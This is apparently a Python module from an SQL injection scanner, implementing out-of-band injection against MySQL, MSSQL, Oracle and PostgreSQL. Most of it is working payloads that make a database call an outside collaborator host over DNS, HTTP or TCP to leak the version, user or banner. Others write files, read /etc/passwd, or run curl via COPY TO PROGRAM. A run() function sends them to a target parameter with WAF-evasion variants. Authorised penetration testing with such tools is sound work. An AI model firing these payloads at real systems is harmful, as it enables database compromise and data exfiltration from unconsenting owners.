"""
Technique: Out-of-Band (OOB) SQLi via DNS/HTTP
------------------------------------------------
When no in-band channel exists (blind, filtered, async processing),
use OOB channels — DNS lookups or HTTP requests triggered by the DB.

Requirements:
  - An external interaction server (Burp Collaborator, interactsh, etc.)
  - DB must have network access / privileges

Techniques per DB:
  MySQL      : LOAD_FILE + UNC path, SELECT INTO OUTFILE, sys_eval (via UDF)
  MSSQL      : xp_dirtree, xp_fileexist, OpenRowSet, xp_cmdshell
  Oracle     : UTL_HTTP, UTL_FILE, DBMS_LDAP, UTL_DNS
  PostgreSQL : COPY TO/FROM, lo_export, dblink

DNS exfil pattern:
  Encode extracted data as subdomain: version.attacker.com
  → DB makes DNS lookup → attacker sees lookup in logs
"""

from ..core import request, R, G, Y, C, DIM, BOLD, RST
from ..tamper.engine import generate_variants

# OOB payloads per DB — {collab} placeholder for callback domain
OOB_PAYLOADS = {
    "MySQL": [
        # DNS via LOAD_FILE UNC (Windows MySQL only)
        ("load_file_unc",
         "' AND LOAD_FILE(CONCAT('\\\\\\\\',VERSION(),'.{collab}\\\\x'))--",
         "DNS via LOAD_FILE UNC path"),
        # DNS via SELECT INTO OUTFILE (Linux, if writable)
        ("select_outfile",
         "' UNION SELECT 1 INTO OUTFILE '/var/www/html/z33test.txt'--",
         "File write test"),
        # sys_eval UDF
        ("sys_eval",
         "' AND sys_eval(CONCAT('nslookup ',VERSION(),'.{collab}'))--",
         "DNS via sys_eval UDF"),
    ],
    "MSSQL": [
        # xp_dirtree DNS lookup (most common)
        ("xp_dirtree",
         "'; EXEC master..xp_dirtree '\\\\{collab}\\x'--",
         "DNS via xp_dirtree"),
        # xp_dirtree with data exfil
        ("xp_dirtree_exfil",
         "'; DECLARE @v NVARCHAR(100); SET @v=@@VERSION; EXEC master..xp_dirtree '\\\\'+@v+'.{collab}\\x'--",
         "DNS data exfil via xp_dirtree"),
        # xp_fileexist
        ("xp_fileexist",
         "'; EXEC master..xp_fileexist '\\\\{collab}\\x'--",
         "DNS via xp_fileexist"),
        # OpenRowSet HTTP
        ("openrowset_http",
         "'; SELECT * FROM OPENROWSET('SQLNCLI','server={collab};uid=sa;pwd=sa','SELECT 1')--",
         "HTTP via OpenRowSet"),
        # xp_cmdshell (if enabled)
        ("xp_cmdshell_dns",
         "'; EXEC xp_cmdshell 'nslookup {collab}'--",
         "DNS via xp_cmdshell"),
    ],
    "Oracle": [
        # UTL_HTTP
        ("utl_http",
         "' AND UTL_HTTP.request('http://{collab}/?v='||(SELECT banner FROM v$version WHERE ROWNUM=1))=1--",
         "HTTP via UTL_HTTP"),
        # UTL_DNS
        ("utl_dns",
         "' AND UTL_TCP.connect('tcp','{collab}',80,10)IS NOT NULL--",
         "TCP via UTL_TCP"),
        # DBMS_LDAP
        ("dbms_ldap",
         "' AND DBMS_LDAP.INIT('{collab}',389)IS NOT NULL--",
         "DNS via DBMS_LDAP.INIT"),
        # XXE via XMLType
        ("xmltype_ssrf",
         "' AND (SELECT UTL_HTTP.REQUEST('http://{collab}/?'||(SELECT user FROM dual)) FROM dual) IS NOT NULL--",
         "HTTP SSRF via UTL_HTTP"),
    ],
    "PostgreSQL": [
        # COPY TO (file write)
        ("copy_to",
         "'; COPY (SELECT version()) TO '/tmp/z33test.txt'--",
         "File write via COPY TO"),
        # dblink (HTTP-like)
        ("dblink",
         "' AND (SELECT * FROM dblink('host={collab} user=a password=a dbname=a','SELECT 1') RETURNS (x text))='1'--",
         "OOB via dblink"),
        # lo_export
        ("lo_import",
         "'; SELECT lo_import('/etc/passwd',1337)--",
         "File read via lo_import"),
    ],
}

# Stacked OOB payloads (no quote context needed)
OOB_STACKED = {
    "MSSQL": [
        "1; EXEC master..xp_dirtree '\\\\{collab}\\x'--",
        "1; EXEC master..xp_fileexist '\\\\{collab}\\x'--",
    ],
    "MySQL": [
        "1 AND LOAD_FILE(CONCAT('\\\\\\\\',VERSION(),'.{collab}\\\\x'))",
    ],
    "PostgreSQL": [
        "1; COPY (SELECT current_database()) TO PROGRAM 'curl http://{collab}'--",
    ],
}


def run(url: str, param: str, baseline: dict,
        collab_domain: str, method: str = "GET",
        cookies: str = None, db_hint: str = None,
        waf_name: str = None, tamper: bool = False,
        verbose: bool = True) -> dict:

    results = {
        "technique": "out_of_band",
        "vulnerable": False,
        "payloads_sent": [],
        "db_engine": db_hint,
        "collab_domain": collab_domain,
        "instructions": [],
    }

    if not collab_domain:
        if verbose:
            print(f"  {DIM}[OOB] Skipped — no collaborator domain provided (--collab){RST}")
        return results

    if verbose:
        print(f"\n  {C}[OOB]{RST} Sending OOB payloads → {collab_domain}")
        print(f"  {DIM}    Monitor your collaborator for DNS/HTTP interactions{RST}\n")

    db_order = [db_hint] if db_hint else ["MSSQL", "MySQL", "Oracle", "PostgreSQL"]

    for db in db_order:
        if not db:
            continue
        payloads = OOB_PAYLOADS.get(db, [])
        stacked  = OOB_STACKED.get(db, [])

        all_payloads = [(n, p.replace("{collab}", collab_domain), d)
                        for n, p, d in payloads]
        all_payloads += [("stacked", p.replace("{collab}", collab_domain), "stacked")
                         for p in stacked]

        for name, payload, desc in all_payloads:
            variants = generate_variants(payload, waf_name) if tamper else [("raw", payload)]

            for vname, final_pl in variants[:1]:
                if method.upper() == "GET":
                    resp = request(url, params={param: final_pl}, cookies=cookies)
                else:
                    resp = request(url, method=method, data={param: final_pl}, cookies=cookies)

                sent_info = {
                    "db": db,
                    "name": name,
                    "payload": final_pl[:120],
                    "desc": desc,
                    "status": resp["status"],
                }
                results["payloads_sent"].append(sent_info)

                if verbose:
                    print(f"  {G}[SENT]{RST} {db}/{name} → status:{resp['status']}")

    results["instructions"] = [
        f"1. Check {collab_domain} for DNS lookups or HTTP requests",
        "2. Any interaction confirms OOB SQLi",
        "3. Data in subdomain = successful exfiltration",
        "4. Use Burp Collaborator: Project > Collaborator > Poll now",
        "5. Use interactsh: ./interactsh-client -server interactsh.com",
    ]

    if verbose:
        print(f"\n  {Y}[OOB INSTRUCTIONS]{RST}")
        for step in results["instructions"]:
            print(f"    {step}")

    return results
